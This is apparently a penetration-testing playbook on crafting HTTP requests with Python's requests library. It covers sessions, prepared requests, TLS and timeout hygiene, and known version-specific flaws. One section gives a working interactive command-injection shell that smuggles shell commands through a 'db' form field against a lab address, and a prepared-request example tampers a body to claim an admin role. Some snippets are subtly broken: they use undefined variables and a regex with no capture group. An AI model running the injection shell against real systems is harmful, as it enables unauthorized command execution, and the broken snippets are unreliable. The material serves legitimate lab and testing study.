# Web Requests Playbook

## Scope and toolchain

- Language: Python 3 with `requests` (documented args: `params`, `data`, `json`, `files`, `headers`, `cookies`, `proxies`, `verify`, `allow_redirects`).
- `requests` ships **no default timeout** — every call must pass `timeout=` explicitly.
- `verify=False` disables TLS certificate verification. Use only in controlled labs; prefer a lab CA bundle.
- Precondition for session-based flows: install `requests` (`pip install requests`) and confirm the target base URL / proxy / CA path.
- Confirm the installed version before relying on fixed behavior: `python -c "import requests; print(requests.__version__)"`.

## Baseline request construction

**When to use:** You need full control over method, params, body encoding, headers, cookies, and proxy, and you need to read status, headers, body bytes, cookies, redirect flags, and latency from the response.

**Actions**

1. Set the target URL, query params, headers, cookies, and proxies.
2. Issue a GET with `params=` (query string) and capture status code, headers, `.content` (bytes), `.text` (decoded), `.cookies`, `.is_redirect`, `.is_permanent_redirect`, `.elapsed.total_seconds()`.
3. Issue a POST with `data=` (form encoding) for the same parameter set.
4. Issue a POST with `json=` (JSON body) when the target accepts JSON.
5. Issue a POST with `files=` plus extra `data=` fields for multipart uploads.
6. Send it through a proxy by passing `proxies=`.

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {" " : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")
```

### Parameter encoding reference

| Need | Argument | Wire format |
|---|---|---|
| Query string | `params=` | `?k=v` |
| Form body | `data=` | `application/x-www-form-urlencoded` |
| JSON body | `json=` | `application/json` |
| Multipart | `files=` (+ `data=`) | `multipart/form-data` |
| Raw bytes body | `data=b"..."` | sent as-is |
| Custom headers | `headers=` | replaces matching keys (case-insensitive) |
| Cookie header | `cookies=` | merged into `Cookie:` |

## Session-based multi-step workflows

**When to use:** The target requires state carried across requests (auth cookie, CSRF token, upload GUID). A `Session` persists cookies and connection pooling.

**Actions**

1. Create one `requests.Session()` and reuse it for the whole flow — do not rebuild it per call, or cookies are lost.
2. Authenticate once (register/login), then call the authenticated endpoints with the same session object.
3. Parse identifiers out of responses with `re`.
4. Keep proxy and TLS settings on the session rather than per call, so every request inherits them.

```python
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match(' ' + name + ' ', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## Prepared requests for exact payload control

**When to use:** The exploit needs the exact bytes on the wire — non-standard encoding, hand-built body, or you must diff the payload you constructed against what the server received (`response.request`). This is *not* a raw-socket primitive: duplicate headers are impossible because `requests` headers are a case-insensitive mapping (assigning a duplicate name replaces the prior value).

**Actions**

1. Build a `requests.Request(...)` describing method, URL, and body.
2. Prepare it with `Session.prepare_request()` — not `Request.prepare()` — so session cookies and auth are applied.
3. Overwrite `prepped.body` with the exact payload and fix `Content-Length` to match, otherwise the server may hang or mis-frame.
4. Merge environment proxy/CA settings with `Session.merge_environment_settings()` so the prepared flow honors the lab environment.
5. Send with `s.send(prepped, ...)` and inspect `r.request.headers` / `r.request.body` to confirm what went out.
6. For malformed request lines, or duplicate `Content-Length` / `Transfer-Encoding` fields required by HTTP request-smuggling tests, drop to a lower-level sender (raw socket / `http.client`) — `requests` cannot express them.

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

## Session isolation, implicit credentials, TLS state

**When to use:** The script fetches attacker-controlled or third-party URLs, or you need reproducible lab TLS behavior.

**Actions**

1. Set `Session.trust_env = False` to stop implicit `.netrc` Basic credentials, proxy env vars, and CA bundle paths from being applied. **Version precondition:** releases **before 2.32.4** can select `.netrc` credentials for the wrong host when given a maliciously crafted URL; `trust_env = False` is the documented workaround when upgrading is impossible.
2. Set `Session.verify` to the lab CA bundle path rather than `False`.
3. Set `Session.proxies` explicitly to the intended lab proxy only.
4. Keep any `verify=False` session in a **separate** `Session` object from sessions that require verified TLS. **Version precondition:** in releases **before 2.32.0**, a connection first opened with `verify=False` could be reused for later same-origin requests even when those requests specified `verify=True`; upgrading fixes the pool-state issue, and isolation additionally makes the script auditable.

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem" # Prefer a lab CA over verify=False
s.proxies = {
"http": "http://127.0.0.1:8080",
"https": "http://127.0.0.1:8080",
}
```

| Behavior | Affected versions | Control |
|---|---|---|
| `.netrc` creds sent to wrong host | requests < 2.32.4 | upgrade, or `trust_env = False` |
| `verify=False` connection reused for `verify=True` request | requests < 2.32.0 | upgrade, or separate sessions |
| Env proxy / CA bundle auto-import | all versions | `trust_env = False` + explicit `proxies` / `verify` |

## Reliable exploit loops (bounded, no redirect chasing)

**When to use:** You are running a timing/boolean loop, the target may issue `Location` headers, or the response may be huge/hostile.

**Actions**

1. Always pass `timeout=(connect, read)` — there is no default timeout. Note this is **not** a total wall-clock deadline: the read component bounds the wait *between received bytes*, so a slow-drip server can still hold the connection open indefinitely. Wrap the loop with your own wall-clock cutoff.
2. Set `allow_redirects=False` when the target controls `Location`; validate each hop before following it manually. If redirects are enabled, audit `response.history`.
3. Set `stream=True` for large responses and iterate with `r.iter_content(chunk_size)`.
4. Enforce a hard byte cap and abort when exceeded.
5. Use the response as a context manager so the pooled connection is released even on exception.

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## Interactive RCE shell over an injection point

**When to use:** You have command execution through a parameter and want an operator-driven loop (Python's `cmd` module) to run commands and extract output.

**Actions**

1. Subclass `Cmd`; set `prompt`; implement `default(self, args)` to run each unrecognized input line as a command.
2. Wrap the command in unique echo markers and capture the echoed output with `re.search(..., re.DOTALL)` so the extraction pattern spans newlines.
3. Call `term.cmdloop()` to dispatch input lines interactively.
4. Adjust the injected parameter name, endpoint, and markers to the target's actual field.

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1

term = Terminal()
term.cmdloop()
```

## Pre-flight checklist

| Check | Requirement |
|---|---|
| `requests` version known | `python -c "import requests; print(requests.__version__)"` |
| Timeout set on every call | `timeout=(connect, read)` plus own wall-clock bound |
| TLS policy explicit | `verify=<ca.pem>` or isolated `verify=False` session |
| Env leakage disabled | `trust_env = False` when hitting untrusted URLs |
| Redirects handled | `allow_redirects=False` + manual hop validation |
| Response size bounded | `stream=True` + `iter_content` + hard cap |
| Exact payload control | `prepare_request()` + manual `Content-Length`, or raw socket |
| State carried correctly | one `Session` for the whole flow |
